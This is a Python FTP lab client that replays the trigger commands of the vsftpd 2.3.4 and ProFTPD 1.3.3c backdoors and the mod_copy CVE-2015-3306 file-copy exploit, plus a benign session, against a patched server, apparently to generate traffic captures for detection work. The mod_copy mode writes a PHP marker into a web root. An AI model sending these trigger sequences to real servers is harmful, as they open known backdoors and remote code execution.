# FTP lab client (stdlib ftplib): the command markers of three Metasploit FTP remote-code-execution modules,
# sent to a real (patched, non-vulnerable) ProFTPD. Markers only: no payload is uploaded or run.
"""Modes:
attack-vsftpd    vsftpd_234_backdoor.rb: USER <random>:) then PASS (the 2.3.4 backdoor trigger, CVE-2011-2523)
attack-proftpd   proftpd_133c_backdoor.rb: HELP ACIDBITCHEZ (the 1.3.3c source-tarball backdoor)
attack-modcopy   proftpd_modcopy_exec.rb: SITE CPFR /proc/self/cmdline, SITE CPTO <path>/.<?php ...?> (CVE-2015-3306)
benign           a normal session: login, PWD, LIST, RETR, SITE CHMOD, HELP, HELP SITE, QUIT
Exit 1 when the server never answered.
"""
import ftplib
import sys
import time

host, mode = sys.argv[1], (sys.argv[2] if len(sys.argv) > 2 else "attack-vsftpd")
time.sleep(3)  # let tcpdump start


def cmd(f, line):
    try:
        r = f.sendcmd(line)
    except ftplib.all_errors as e:
        r = str(e)
    print(line, "->", r)
    return r


answered = 0
f = ftplib.FTP(host, timeout=10)
print(f.getwelcome())
answered += 1
if mode == "attack-vsftpd":
    cmd(f, "USER x7Kq:)")
    cmd(f, "PASS lab")
elif mode == "attack-proftpd":
    cmd(f, "HELP ACIDBITCHEZ")
    cmd(f, "HELP ACIDBITCHEZ")
elif mode == "attack-modcopy":
    cmd(f, "SITE CPFR /proc/self/cmdline")
    cmd(f, "SITE CPTO /tmp/.<?php echo 'lab-marker';?>")
    cmd(f, "SITE CPFR /tmp/.<?php echo 'lab-marker';?>")
    cmd(f, "SITE CPTO /var/www/html/lab.php")
elif mode == "benign":
    f.login("testuser", "testpass")
    cmd(f, "PWD")
    f.retrlines("LIST")
    f.retrbinary("RETR readme.txt", lambda b: None)
    cmd(f, "SITE CHMOD 644 readme.txt")
    cmd(f, "HELP")
    cmd(f, "HELP SITE")
else:
    sys.exit(f"Error: unknown mode {mode}")
try:
    f.quit()
except ftplib.all_errors:
    pass
if not answered:
    sys.exit(1)
